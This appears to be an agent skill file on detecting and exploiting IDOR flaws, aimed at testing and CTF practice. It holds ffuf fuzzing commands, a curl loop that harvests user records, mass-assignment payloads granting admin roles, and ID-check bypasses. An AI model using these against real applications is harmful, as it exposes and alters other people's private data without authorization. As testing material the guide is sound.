---
name: idor
description: Insecure Direct Object Reference detection and exploitation. Covers IDOR in URL parameters, API endpoints, file paths, and POST body parameters.
---

# Insecure Direct Object Reference (IDOR)

## What to Look For

IDOR exists when an application uses user-supplied input to access objects directly without verifying authorization. Common in APIs, file downloads, and profile pages.

## Detection Methodology

### Step 1: Identify Object References

Find parameters that reference specific objects:

```
# URL parameters
/user?id=1
/profile?user_id=42
/document/123/download
/api/v1/orders/456
/invoice?file=report_2024.pdf

# POST body
{"user_id": 1, "action": "get_data"}
{"order_id": "ORD-12345"}

# Cookies or headers
Cookie: user=admin
X-User-Id: 5
```

### Step 2: Map Your Own Resources

Note the IDs associated with your account:

1. Your user ID, profile ID, account ID.
2. Any documents, orders, messages, or files you own.
3. Note the format: integer (1, 2, 3), UUID, username, slug.

### Step 3: Swap or Iterate IDs

Change the ID to reference another user's resources:

```
# Numeric IDs: try sequential values
/user?id=1    (your account)
/user?id=2    (someone else?)
/user?id=3
/user?id=0    (admin?)
/user?id=-1   (edge case)

# UUID: try known or predictable UUIDs
/api/user/550e8400-e29b-41d4-a716-446655440000

# Usernames
/profile?name=admin
/profile?name=administrator
/profile?name=root
```

## Common IDOR Patterns

### User Data Access

```
GET /api/users/1          → your profile
GET /api/users/2          → another user's profile?
GET /api/users/me         → your profile (check if changing works)
POST /api/users/1/update  → can you update user 2?
```

### File Download

```
GET /download?file=statement_user123.pdf
GET /download?file=statement_user124.pdf

GET /files/invoice_001.pdf
GET /files/invoice_002.pdf
```

### API Endpoints

```
GET /api/v1/customers/1/accounts
GET /api/v1/customers/2/accounts

GET /api/orders/1001
GET /api/orders/1002

GET /api/messages/42
GET /api/messages/43
```

### POST Body Parameters

```json
POST /api/transfer
{"from_account": "ACC_001", "to_account": "ACC_002", "amount": 100}

# Try changing to_account to someone else's, or from_account if you shouldn't control it.
```

### Hidden Parameters

Fuzz parameters that are not visible in the UI:

```bash
# Parameter discovery
ffuf -u "http://target/api/user?FUZZ=1" -w /usr/share/wordlists/params.txt

# ID fuzzing
ffuf -u "http://target/api/user?id=FUZZ" -w /usr/share/seclists/Fuzzing/numbers.txt
```

## Exploitation Techniques

### Mass Enumeration

Once you confirm IDOR on one ID, enumerate across the full range:

```bash
# Sequential IDs
for i in $(seq 1 100); do
  curl -s -b "session=YOUR_SESSION" "http://target/api/users/$i" >> users.json
done

# With ffuf
ffuf -u "http://target/api/users/FUZZ" -w seq.txt -b "session=YOUR_SESSION" -mc 200
```

### IDOR in Multi-Step Flows

1. Create a resource. Note the resource ID.
2. Try to access or modify the same resource ID from a different (lower privilege) account.
3. Check if you can set resource ownership to another user during creation.

### API Parameter Tampering

```
# Add parameters the UI does not expose
POST /api/profile/update
{"name": "test", "email": "test@test.com", "role": "admin", "is_admin": true}

# Change HTTP method
GET /api/users/1   → 403 Forbidden
PUT /api/users/1   → 200 OK

# Add debug parameters
GET /api/users/2?debug=true
GET /api/users/2?admin=true
GET /api/users/2?verbose=1
```

### Bypassing ID Checks

When numeric IDs are validated, try alternative representations:

```
# Different number formats
user_id=1
user_id=01
user_id=0x1
user_id=1.0
user_id=1a  (if backend casts to int)

# Array wrapping (type juggling)
user_id[]=1&user_id[]=2

# JSON type confusion
{"user_id": "1"}    vs  {"user_id": 1}
{"user_id": [1]}
```

## CTF Patterns

1. Register two accounts. Use account A to find account B's data via IDOR.
2. Flags are often stored in user profiles, private documents, or admin-only endpoints.
3. Check for admin accounts: try `user_id=1`, `role=admin`, `user_id=0`.
4. API documentation may be at `/api`, `/swagger`, `/docs`, `/graphql` (GraphiQL).
5. Some challenges require IDOR to modify data, not just read it. Try PUT/POST/PATCH on other users' resources.
6. UUID-based IDOR: look for UUID leaks in public pages, comments, or error messages to use as IDOR targets.
